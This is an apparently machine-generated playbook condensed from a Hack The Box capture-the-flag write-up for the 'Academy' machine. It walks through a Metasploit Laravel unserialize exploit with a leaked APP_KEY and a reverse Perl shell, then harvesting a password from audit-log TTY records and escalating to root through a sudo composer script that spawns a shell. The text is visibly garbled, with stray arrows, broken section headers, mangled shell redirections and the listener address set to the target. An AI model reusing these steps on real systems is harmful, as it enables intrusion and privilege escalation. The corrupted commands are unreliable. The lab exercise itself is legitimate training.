# Academy - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5E064A5ADE5AEB68`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Academy/academy-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Academy/academy-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Academy - Write-up.

## Concept

Reproduce the documented solution for Academy - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Academy - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port and service discovery scan with nmap:
- So let’s enumerate with ffuf:
- The RCE exploit requires the APP_KEY but we just get it through the leak.
- 2021-03-02

## Tools

nmap, ffuf, netcat, python, strings, file, git

## Phases

### recon: Port and service discovery scan with nmap:

→ , , →

```bash
Nmap scan report for academy.htb ({target_ip})
Host is up (0.030s latency).
Not shown: 65532 closed ports
PORT
STATE SERVICE VERSION
22/tcp
open ssh
OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|
3072 c0:90:a3:d8:35:25:6f:fa:33:06:cf:80:13:a0:a5:53 (RSA)
|
256 2a:d5:4b:d0:46:f0:ed:c9:3c:8d:f6:5d:ab:ae:77:96 (ECDSA)
|_ 256 e1:64:14:c3:cc:51:b2:3b:a6:28:a7:b1:ae:5f:45:35 (ED25519)
80/tcp
open http
Apache httpd 2.4.41 ((Ubuntu))
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Hack The Box Academy
33060/tcp open mysqlx?
| fingerprint-strings:
|
DNSStatusRequestTCP, LDAPSearchReq, NotesRPC, SSLSessionReq, TLSSessionReq, X11Probe, afp:
|
Invalid message"
|_
HY000
1 service unrecognized despite returning data. If you know the service/version, please submit
the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
```

**Expected:** # Nmap 7.91 scan initiated Tue Feb 2 18:57:09 2021 as: nmap -sSVC -p- -v -oA nmap_scan
{target_ip}
...
SF-Port33060-TCP:V=7.91%I=7%D=2/2%Time=6019928E%P=x86_64-unknown-linux-gnu
SF:%r(NULL,9,"\x05\0\0\0\x0b\x08\x05\x1a\0")%r(GenericLines,9,"\x05\0\0\0\
SF:x0b\x08\x05\x1a\0")%r(GetRequest,9,"\x05\0\0\0\x0b\x08\x05\x1a\0")%r(HT
SF:TPOptions,9,"\x05\0\0\0\x0b\x08\x05\x1a\0")%r(RTSPRequest,9,"\x05\0\0\0

### enumeration: So let’s enumerate with ffuf:

, →

**Expected:** $ ffuf -u http://academy.htb/FUZZ -c -w
/usr/share/seclists/Discovery/Web-Content/raft-small-files-lowercase.txt -fc 403
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\

### exploitation: The RCE exploit requires the APP_KEY but we just get it through the leak.

, → , → , → , →

```python
Name
Current Setting
Required Description
----
---------------
-------- -----------
APP_KEY
dBLUaMuZz7Iq06XtL/Xnz/90Ejq+DEEynggqubHWFj0= no
The base64 encoded
APP_KEY string from the .env file
```

**Expected:** msf6 exploit(unix/http/laravel_token_unserialize_exec) > options
...
Module options (exploit/unix/http/laravel_token_unserialize_exec):
...
Proxies
no
A proxy chain of format
type:host:port[,type:host:port][...]
...
RHOSTS
{target_ip}
yes
The target host(s),
range CIDR identifier, or hosts file with syntax 'file:'
...
RPORT
80
yes
The target port (TCP)
SSL
false
no
Negotiate SSL/TLS for
outgoing connections
...
TARGETURI /
yes
Path to target webapp
VHOST
dev-staging-01.academy.htb
no
HTTP server virtual host
...
Payload options (cmd/unix/reverse_perl):
...
Name
Current Setting Required Description

### analysis: 2021-03-02

, → , →

```bash
Id Name
-- ----
0
Automatic
```

**Expected:** ----
--------------- -------- -----------
LHOST {target_ip}
yes
The listen address (an interface may be specified)
LPORT 4444
yes
The listen port
...
Exploit target:
...
msf6 exploit(unix/http/laravel_token_unserialize_exec) > run
...
[*] Started reverse TCP handler on {target_ip}:4444
[*] Command shell session 3 opened ({target_ip}:4444 -> {target_ip}:44738) at 2021-02-02
19:57:43 +0100
...
[*] Command shell session 4 opened ({target_ip}:4444 -> {target_ip}:44740) at 2021-02-02
19:57:44 +0100
...
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

### analysis: .

, →

```python
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
(inside the nc session) CTRL+Z;stty raw -echo; fg; ls; export SHELL=/bin/bash; export
TERM=screen; stty rows 38 columns 116; reset;
```

### analysis: There are some interesting files but password are redacted.

, → , → , → → , → , → ,

**Expected:** $ grep -ri password /var/log 2>/dev/null
...
/var/log/installer/subiquity-debug.log.1758:2020-08-07 12:07:02,431 DEBUG
subiquity.controllers.identity:70 IdentityController.done next_screen
...
user_spec={'hostname': 'academy', 'realname': 'egre55', 'username': 'egre55', 'password':
...
''}
...
...
/var/log/cloud-init.log:2020-08-07 12:12:07,195 - util.py[DEBUG]: Running hidden command to
protect sensitive input/output logstring: ['useradd', 'egre55', '--comment', 'egre55',
...
'--groups', 'adm,cdrom,dip,plugdev,lxd,sudo', '--password', 'REDACTED', '--shell',
...
'/bin/bash', '-m']
...
...

### analysis: Logging Passwords on Linux

→ ,

**Expected:** $ grep -r 'comm="sudo"' /var/log/audit
$ grep -r 'comm="su"' /var/log/audit
/var/log/audit/audit.log.3:type=TTY msg=audit(1597199293.906:84): tty pid=2520 uid=1002 auid=0
ses=1 major=4 minor=1 comm="su" data=6D7262336E5F41634064336D79210A

### analysis: So let’s do that:

→ , → , → , → , → , → , , → , →

**Expected:** $ TF=$(mktemp -d)
$ echo '{"scripts":{"x":"/bin/sh -i 0&3 2>&3"}}'>$TF/composer.json
$ sudo composer --working-dir=$TF run-script x
sudo composer --working-dir=$TF run-script x
PHP Warning: PHP Startup: Unable to load dynamic library 'mysqli.so' (tried:
/usr/lib/php/20190902/mysqli.so (/usr/lib/php/20190902/mysqli.so: undefined symbol:
...
mysqlnd_global_stats), /usr/lib/php/20190902/mysqli.so.so
...
(/usr/lib/php/20190902/mysqli.so.so: cannot open shared object file: No such file or
...
directory)) in Unknown on line 0
...
PHP Warning: PHP Startup: Unable to load dynamic library 'pdo_mysql.so' (tried:
/usr/lib/php/20190902/pdo_mysql.so (/usr/lib/php/20190902/pdo_mysql.so: undefined symbol:
...
mysqlnd_allocator), /usr/lib/php/20190902/pdo_mysql.so.so
...
(/usr/lib/php/20190902/pdo_mysql.so.so: cannot open shared object file: No such file or
...
directory)) in Unknown on line 0
...
Do not run Composer as root/super user! See https://getcomposer.org/root for details
> /bin/sh -i 0&3 2>&3
# id
id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/root.txt
cat /root/root.txt
9ba239e4f7e863aeaec4558360d77078

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Academy/academy-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Academy/academy-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
